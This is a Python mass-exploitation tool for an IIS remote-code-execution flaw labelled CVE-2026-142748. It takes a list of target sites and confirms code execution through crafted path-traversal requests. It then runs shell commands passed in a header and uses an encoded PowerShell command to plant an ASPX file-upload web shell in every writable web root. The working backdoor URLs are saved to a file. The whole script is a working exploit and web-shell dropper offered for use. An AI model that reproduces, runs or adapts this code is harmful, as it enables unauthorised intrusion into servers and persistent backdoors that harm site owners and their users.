#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""NemesIIS uploader dropper - CVE-2026-142748 (fast, threaded, colored).

Asks for a .txt list of sites, confirms the RCE, writes a tiny ASPX file
uploader into every writable IIS web root found (config + default), verifies
it over HTTP, and saves every WORKING uploader URL to upsvuln.txt
immediately, one line per host (flush on write).

Run:  python NemesIIS-upscan.py
"""

import argparse
import base64
import os
import re
import socket
import ssl
import sys
import threading
import time
import uuid
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urlsplit

LS, LQ, RQ = "\u2028", "\u201c", "\u201d"
RCE_PREFIX = "NEMESIIS-RCE:"
UP_MARK = "NEMESIIS-UP"
OUT_FILE, ERR_FILE = "o", "e"
CMD_HEADER, TOKEN_HEADER = "X-C", "X-NT"
MAX_SEGMENT_DEFAULT, DOTS_DEFAULT = 260, 8
PATHINFO_PAD, PATHINFO_QUERY = "s" * 42, "?x"
WINSXS_PREFIX = "Windows/WinSxS/"
UP_NAME = "n.aspx"

WINSXS_FALLBACK = [
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_a0c3511bd585129a",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_59161a44c108e994",
]

_SAFE = frozenset("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ"
                  "0123456789-._~!$'()*+,;=:@&")

UPLOADER = (
    '<%@ Page Language="C#" ValidateRequest="false" %>'
    '<% if(Request.Files.Count>0){ var F=Request.Files[0];'
    ' F.SaveAs(Server.MapPath("~/"+F.FileName),true);'
    ' Response.Write("UPLOADED:"+F.FileName); } %>'
    '<!DOCTYPE html><html><body>' + UP_MARK +
    '<form method="post" enctype="multipart/form-data">'
    '<input type="file" name="f"><input type="submit" value="upload">'
    '</form></body></html>'
)


# ------------------------------- colors -------------------------------

def _ansi():
    if os.name != "nt":
        return
    try:
        import ctypes
        ctypes.windll.kernel32.SetConsoleMode(
            ctypes.windll.kernel32.GetStdHandle(-11), 7)
    except (AttributeError, OSError):
        pass


USE_COLOR = sys.stdout.isatty()


class C:
    R = "\x1b[0m"; B = "\x1b[1m"; D = "\x1b[2m"
    RED = "\x1b[91m"; GRN = "\x1b[92m"; YEL = "\x1b[93m"
    CYN = "\x1b[96m"; GRY = "\x1b[90m"


def col(t, *c):
    return str(t) if not USE_COLOR else "".join(c) + str(t) + C.R


LOCK = threading.Lock()


def emit(*p):
    with LOCK:
        print(" ".join(str(x) for x in p), flush=True)


def info(m=""):
    emit(col("[*]", C.CYN), m)


def good(m=""):
    emit(col("[+]", C.GRN, C.B), m)


def bad(m=""):
    emit(col("[-]", C.RED, C.B), m)


def warn(m=""):
    emit(col("[!]", C.YEL, C.B), m)


# ---------------------------- exploit core ----------------------------

def pct(t):
    out = []
    for ch in t:
        if ch in _SAFE:
            out.append(ch)
        else:
            out.extend("%%%02X" % b for b in ch.encode("utf-8"))
    return "".join(out)


def payload(kind):
    head = ":" + RQ + ",1)"
    if kind == "check":
        body = ["Dim r=HttpContext.Current.Response",
                "r.Write(" + LQ + RCE_PREFIX + RQ + " & HttpContext.Current.Request.Headers("
                + LQ + TOKEN_HEADER + RQ + ") & " + LQ + ":" + RQ
                + " & System.Environment.MachineName)", "r.End"]
    elif kind == "spawn":
        body = ["Diagnostics.Process.Start(New Diagnostics.ProcessStartInfo(" + LQ + "cmd"
                + RQ + ",HttpContext.Current.Request.Headers(" + LQ + CMD_HEADER
                + RQ + "))With{.UseShellExecute=False}).WaitForExit()"]
    else:
        body = ["Dim r=HttpContext.Current.Response",
                "Dim t=System.IO.Path.GetTempPath",
                "r.WriteFile(t & " + LQ + OUT_FILE + RQ + ")",
                "r.WriteFile(t & " + LQ + ERR_FILE + RQ + ")", "r.End"]
    return LS.join([head, "#If P=0", "End Sub", "Shared Sub New", *body,
                    "End Sub", "Sub R(__ctrl)", "#Const P=1", "#EndIf"])


CHECK_B, SPAWN_B, READ_B = payload("check"), payload("spawn"), payload("read")


def build_path(target_rel, body, nonce, dots, maxseg):
    seg = body + LS + "'" + nonce
    if len(seg) > maxseg:
        raise ValueError("segment too long")
    depth = 1 + dots + len(target_rel.split("/")) + 1
    return ("/(X(A))/" + pct(seg) + "/..." * dots + "/" + target_rel
            + "/" + PATHINFO_PAD + "/..?" + "\\.." * depth + PATHINFO_QUERY)


class NetError(Exception):
    pass


def http_get(target, path, headers, timeout):
    p = urlsplit(target)
    tls = p.scheme == "https"
    host, port = p.hostname, p.port or (443 if tls else 80)
    lines = ["GET " + path + " HTTP/1.1", "Host: " + p.netloc,
             "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
             "Accept: */*", "Accept-Encoding: identity", "Connection: close"]
    for k, v in (headers or {}).items():
        lines.append("%s: %s" % (k, v))
    req = ("\r\n".join(lines) + "\r\n\r\n").encode("ascii")
    try:
        s = socket.create_connection((host, port), timeout=timeout)
    except socket.gaierror as e:
        raise NetError("DNS failed: %s" % e)
    except socket.timeout:
        raise NetError("connect timeout")
    except ConnectionRefusedError:
        raise NetError("connection refused")
    except OSError as e:
        raise NetError("connect error: %s" % e)
    try:
        if tls:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            try:
                s = ctx.wrap_socket(s, server_hostname=host)
            except ssl.SSLError as e:
                raise NetError("TLS error: %s" % e)
        s.settimeout(timeout)
        s.sendall(req)
        data = b""
        while True:
            try:
                c = s.recv(65536)
            except (socket.timeout, OSError):
                break
            if not c:
                break
            data += c
    finally:
        try:
            s.close()
        except OSError:
            pass
    head, _, body = data.partition(b"\r\n\r\n")
    status = head.split(b"\r\n", 1)[0].decode("latin-1") if head else "(no response)"
    return status, body


def dec(b):
    for e in ("utf-8", "cp437", "cp1252", "latin-1"):
        try:
            return b.decode(e)
        except UnicodeDecodeError:
            continue
    return b.decode("latin-1", "replace")


class Cfg:
    def __init__(self, timeout=8.0, dots=DOTS_DEFAULT, maxseg=MAX_SEGMENT_DEFAULT,
                 retries=3, delay=0.25):
        self.timeout, self.dots, self.maxseg = timeout, dots, maxseg
        self.retries, self.delay = retries, delay


def run_cmd(cfg, host, rel, command):
    """spawn + read with per-execution random token (no stale output)."""
    token = "NEM-" + uuid.uuid4().hex[:12].upper()
    cmdline = ("/c (del %TEMP%\\" + OUT_FILE + " %TEMP%\\" + ERR_FILE + " 2>nul)"
               + " & (" + command + ")"
               + " > %TEMP%\\" + OUT_FILE + " 2> %TEMP%\\" + ERR_FILE
               + " & echo " + token + ">>%TEMP%\\" + OUT_FILE)
    st1, b1 = http_get(host, build_path(rel, SPAWN_B, uuid.uuid4().hex[:8],
                                        cfg.dots, cfg.maxseg),
                       {CMD_HEADER: cmdline}, cfg.timeout)
    if " 200 " not in st1 and " 500 " not in st1:
        return False, "", dec(b1)
    st2, text = "", ""
    for _ in range(max(0, cfg.retries)):
        st2, b2 = http_get(host, build_path(rel, READ_B, uuid.uuid4().hex[:8],
                                            cfg.dots, cfg.maxseg), {}, cfg.timeout)
        text = dec(b2)
        if token in text:
            out, _, rest = text.partition(token)
            return True, out.rstrip("\r\n"), rest
        if " 200 " not in st2:
            break
        time.sleep(cfg.delay)
    return False, "", text


def ps_drop_command():
    b64 = base64.b64encode(UPLOADER.encode("utf-8")).decode("ascii")
    ps = (
        "$c=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('" + b64 + "'));"
        "$d=@('C:\\inetpub\\wwwroot');"
        "$sd=$env:SystemDrive;"
        "try{$t=[IO.File]::ReadAllText('C:\\Windows\\System32\\inetsrv\\config\\applicationHost.config');"
        "foreach($m in [regex]::Matches($t,'physicalPath=\\x22([^\\x22]+)\\x22')){"
        "$v=$m.Groups[1].Value -replace '%SystemDrive%',$sd -replace '%SystemRoot%','C:\\Windows';"
        "$d+=$v }}catch{};"
        "$seen=@{};"
        "foreach($x in $d){ if($x -and -not $seen.ContainsKey($x)){ $seen[$x]=1;"
        " try{ if(Test-Path $x){ $f=Join-Path $x '" + UP_NAME + "';"
        "[IO.File]::WriteAllText($f,$c);"
        " if(Test-Path $f){ Write-Output ('WROOT='+$x) } } }catch{} } }")
    return 'powershell -nop -c "' + ps + '"'


# ----------------------------- per host -------------------------------

def scan(host, cfg, winsxs):
    t0 = time.time()
    res = {"url": host, "state": "no", "status": "", "msg": "",
           "uurl": "", "roots": [], "elapsed": 0.0, "machine": ""}

    token = uuid.uuid4().hex
    rel, last = None, ""
    counts = {}
    for cand in winsxs:
        try:
            st, b = http_get(host, build_path(cand, CHECK_B, uuid.uuid4().hex[:8],
                                              cfg.dots, cfg.maxseg),
                             {TOKEN_HEADER: token}, cfg.timeout)
        except NetError as e:
            res.update(state="error", msg=str(e), elapsed=time.time() - t0)
            return res
        last = st
        counts[st] = counts.get(st, 0) + 1
        text = dec(b)
        mk = RCE_PREFIX + token + ":"
        if mk in text:
            res["machine"] = re.split(r"[\s<>&\"']", text.split(mk, 1)[1], 1)[0]
            rel = cand
            break
    if rel is None:
        res.update(state="no", status=max(counts, key=counts.get) if counts else last,
                   elapsed=time.time() - t0)
        return res

    ok, out, err = run_cmd(cfg, host, rel, ps_drop_command())
    if not ok:
        res.update(state="vuln", msg="drop failed (no verified output)",
                   elapsed=time.time() - t0)
        return res

    roots = []
    for ln in out.splitlines():
        ln = ln.strip()
        if ln.startswith("WROOT="):
            r = ln[6:].strip()
            if r and r.lower() not in {x.lower() for x in roots}:
                roots.append(r)
    res["roots"] = roots
    res["elapsed"] = time.time() - t0

    if not roots:
        res.update(state="vuln", msg="no writable web root" +
                   (" (%s)" % err.strip()[:80] if err.strip() else ""))
        return res

    # verify the uploader over HTTP
    uurl = host.rstrip("/") + "/" + UP_NAME
    try:
        st, b = http_get(host, "/" + UP_NAME, {}, cfg.timeout)
    except NetError as e:
        res.update(state="written", msg="written but verify: %s" % e, uurl=uurl)
        return res
    if " 200 " in st and UP_MARK.encode() in b:
        res.update(state="up", uurl=uurl)
    else:
        res.update(state="written", uurl=uurl,
                   msg="written to %s but not reachable at /%s (%s)"
                       % (roots[0], UP_NAME, st))
    return res


# ------------------------------- main ---------------------------------

def build_parser():
    p = argparse.ArgumentParser(
        prog="NemesIIS-upscan.py",
        description="Drops an ASPX uploader into IIS web roots via "
                    "CVE-2026-142748 and saves working uploader URLs to "
                    "upsvuln.txt line by line. Run with no arguments.")
    p.add_argument("--threads", type=int, default=15)
    p.add_argument("--timeout", type=float, default=8.0)
    p.add_argument("--out", default="upsvuln.txt")
    p.add_argument("--winsxs-file", default=None)
    p.add_argument("--no-color", action="store_true")
    return p


def load_hosts(path):
    seen, out = set(), []
    with open(path, "r", encoding="utf-8", errors="replace") as fh:
        for line in fh.read().splitlines():
            s = line.split("#", 1)[0].strip().strip('"').strip("'")
            if not s:
                continue
            if not re.match(r"^https?://", s, re.I):
                s = "http://" + s
            if not urlsplit(s).hostname:
                continue
            s = s.rstrip("/")
            if s not in seen:
                seen.add(s)
                out.append(s)
    return out


def load_winsxs(path):
    names = None
    try:
        with open(path or os.path.join(os.path.dirname(os.path.abspath(__file__)),
                                       "winsxs.txt"), "r", encoding="utf-8") as fh:
            names = [ln.split("#", 1)[0].strip() for ln in fh]
            names = [n for n in names if n]
    except OSError:
        names = None
    out = []
    for e in names or WINSXS_FALLBACK:
        e = e.replace("\\", "/")
        out.append(e if (e.startswith(WINSXS_PREFIX) or "/" in e)
                   else WINSXS_PREFIX + e + "/default.aspx")
    return out


def main(argv=None):
    global USE_COLOR
    a = build_parser().parse_args(argv)
    USE_COLOR = not a.no_color
    _ansi()
    emit(col("=" * 62, C.CYN, C.B))
    emit(col("  NemesIIS uploader dropper - CVE-2026-142748", C.CYN, C.B))
    emit(col("  dropper -> webroot | verified URL -> upsvuln.txt", C.CYN, C.B))
    emit(col("=" * 62, C.CYN, C.B))
    emit()
    while True:
        try:
            path = input(col("[?]", C.CYN, C.B) + " Path to sites list (.txt): ").strip().strip('"')
        except (EOFError, KeyboardInterrupt):
            print()
            return 130
        if path and os.path.isfile(path):
            break
        warn("File not found: %s" % path)
    hosts = load_hosts(path)
    if not hosts:
        bad("No valid targets in %s" % path)
        return 1

    out_path = os.path.abspath(a.out)
    existing = set()
    try:
        with open(out_path, encoding="utf-8") as fh:
            existing = {ln.strip() for ln in fh if ln.strip()}
    except OSError:
        pass

    cfg = Cfg(timeout=a.timeout)
    winsxs = load_winsxs(a.winsxs_file)
    info("List : %s (%d target%s)" % (path, len(hosts), "" if len(hosts) == 1 else "s"))
    info("Out  : %s" % out_path)
    emit()

    total, done = len(hosts), 0
    stats = {"up": 0, "written": 0, "vuln": 0, "no": 0, "error": 0, "saved": 0}
    started = time.time()
    fh = open(out_path, "a", encoding="utf-8")
    flock = threading.Lock()

    def save(url):
        with flock:
            if not url or url in existing:
                return False
            fh.write(url + "\n"); fh.flush(); existing.add(url)
            return True

    def report(r):
        nonlocal done
        with LOCK:
            done += 1
            pre = col("[%d/%d]" % (done, total), C.GRY)
            u = col(r["url"], C.CYN)
            el = col("(%.1fs)" % r["elapsed"], C.GRY)
            st = r["state"]
            if st == "error":
                stats["error"] += 1
                print(pre, col("[-]", C.YEL), u, col(r["msg"], C.YEL), flush=True)
            elif st == "no":
                stats["no"] += 1
                print(pre, col("[-]", C.RED), u, col(r["status"], C.RED), el, flush=True)
            elif st == "vuln":
                stats["vuln"] += 1
                print(pre, col("[~]", C.YEL), u, col("vuln, " + r["msg"], C.YEL),
                      el, flush=True)
            elif st == "written":
                stats["written"] += 1
                print(pre, col("[~]", C.YEL), u, col("written: " + r["msg"], C.YEL),
                      col(r["uurl"], C.GRY), el, flush=True)
            else:
                stats["up"] += 1
                print(pre, col("[+]", C.GRN, C.B), u,
                      col("UPLOADER LIVE", C.GRN, C.B),
                      col(r["uurl"], C.GRN),
                      col("roots=%d" % len(r["roots"]), C.GRY), el, flush=True)
        if r["state"] == "up" and save(r["uurl"]):
            stats["saved"] += 1
            emit("      " + col("saved -> %s" % out_path, C.GRN, C.D))

    pool = ThreadPoolExecutor(max_workers=max(1, a.threads))
    futs = {pool.submit(scan, h, cfg, winsxs): h for h in hosts}
    try:
        for f in as_completed(futs):
            try:
                report(f.result())
            except Exception as e:
                report({"url": futs[f], "state": "error", "msg": "internal: %r" % e,
                        "elapsed": 0.0})
    except KeyboardInterrupt:
        warn("Interrupted - saved results stay in %s" % out_path)
    finally:
        pool.shutdown(wait=False, cancel_futures=True)
        try:
            fh.close()
        except OSError:
            pass

    emit()
    emit(col("-" * 62, C.CYN))
    emit(col("Summary", C.CYN, C.B))
    emit("  scanned        : %d/%d" % (done, total))
    emit("  uploader live  : %d  %s" % (stats["up"],
         col("(new saves: %d)" % stats["saved"], C.GRN)))
    emit("  written only   : %d" % stats["written"])
    emit("  vuln no write  : %d" % stats["vuln"])
    emit("  clean / errors : %d / %d" % (stats["no"], stats["error"]))
    emit("  elapsed        : %.1fs" % (time.time() - started))
    emit("  saved to       : %s" % col(out_path, C.GRN, C.B))
    emit(col("-" * 62, C.CYN))
    return 0


if __name__ == "__main__":
    sys.exit(main())
